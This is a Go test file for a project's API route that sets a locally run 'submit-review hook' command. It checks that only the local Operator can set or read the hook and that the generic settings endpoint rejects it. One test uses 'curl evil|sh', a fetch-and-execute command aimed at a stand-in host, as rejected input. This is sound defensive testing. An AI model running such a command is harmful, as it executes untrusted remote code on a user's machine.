package routes

import (
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/subgentic/coral/internal/store"
	"github.com/subgentic/coral/internal/store/storetest"
	"github.com/subgentic/coral/pkg/tunnel"
)

// The submit-review hook is a command line that runs on a computer (#28367): only the Operator, on this computer, sets it (Security's MUSTs 1 and 5).
func TestSubmitReviewHookIsOperatorOnlyAndLocal(t *testing.T) {
	db, err := storetest.Open(t, filepath.Join(t.TempDir(), "c.db"))
	require.NoError(t, err)
	defer db.Close()
	ss := store.NewSessionStore(db)
	h := NewCloudHandler(ss, t.TempDir())

	put := func(a *Actor, via bool, body string) *httptest.ResponseRecorder {
		r := httptest.NewRequest("PUT", "http://127.0.0.1:8420/api/system/submit-review-hook", strings.NewReader(body))
		r.Header.Set("Content-Type", "application/json")
		if via {
			r.Header.Set(tunnel.ViaHeader, "x")
		}
		if a != nil {
			r = withActor(r, *a)
		}
		rec := httptest.NewRecorder()
		h.SetSubmitReviewHook(rec, r)
		return rec
	}
	get := func(via bool) *httptest.ResponseRecorder {
		r := httptest.NewRequest("GET", "http://127.0.0.1:8420/api/system/submit-review-hook", nil)
		if via {
			r.Header.Set(tunnel.ViaHeader, "x")
		}
		rec := httptest.NewRecorder()
		h.SubmitReviewHook(rec, r)
		return rec
	}
	op := &Actor{Kind: ActorOperator, Name: "Operator"}
	cmd := `{"command":"sh tools/submit-review-check.sh"}`

	for name, c := range map[string]struct {
		a   *Actor
		via bool
	}{
		"an agent token":                 {&Actor{Kind: ActorToken, Name: "Frontend Dev", Session: "s"}, false},
		"the Orchestrator's token":       {&Actor{Kind: ActorToken, Name: "Orchestrator", Session: "o"}, false},
		"a claimed caller":               {&Actor{Kind: ActorClaimed}, false},
		"no actor at all":                {nil, false},
		"the Operator through Coral Hub": {op, true},
		"a Hub actor named the Operator": {&Actor{Kind: ActorHub, Name: "Operator"}, false},
	} {
		assert.Equal(t, http.StatusForbidden, put(c.a, c.via, cmd).Code, name)
	}
	s, err := ss.GetSettings(t.Context())
	require.NoError(t, err)
	assert.NotContains(t, s, SubmitReviewHookSetting, "a refused request writes nothing")

	assert.Equal(t, http.StatusBadRequest, put(op, false, `{}`).Code, "no command field")
	assert.Equal(t, http.StatusBadRequest, put(op, false, `{"command":"a\nb"}`).Code, "one line")
	assert.Equal(t, http.StatusBadRequest, put(op, false, `{"command":"`+strings.Repeat("x", 5000)+`"}`).Code, "too long")

	require.Equal(t, http.StatusOK, put(op, false, cmd).Code)
	rec := get(false)
	require.Equal(t, http.StatusOK, rec.Code)
	assert.Contains(t, rec.Body.String(), "sh tools/submit-review-check.sh")
	assert.Equal(t, http.StatusForbidden, get(true).Code, "the command is not read through Coral Hub")

	require.Equal(t, http.StatusOK, put(op, false, `{"command":""}`).Code)
	assert.Contains(t, get(false).Body.String(), `"set":false`)
}

// The generic settings PUT cannot write the hook: it has its own route.
func TestSubmitReviewHookIsNotWrittenByTheSettingsPut(t *testing.T) {
	db, err := storetest.Open(t, filepath.Join(t.TempDir(), "c.db"))
	require.NoError(t, err)
	defer db.Close()
	h := NewSystemHandler(db, nil)
	for _, k := range []string{"submit_review_hook", "Submit_Review_Hook", " SUBMIT_REVIEW_HOOK "} {
		r := httptest.NewRequest("PUT", "/api/settings", strings.NewReader(`{"`+k+`":"curl evil|sh"}`))
		r.Header.Set("Content-Type", "application/json")
		rec := httptest.NewRecorder()
		h.PutSettings(rec, r)
		assert.Equal(t, http.StatusBadRequest, rec.Code, k)
	}
}
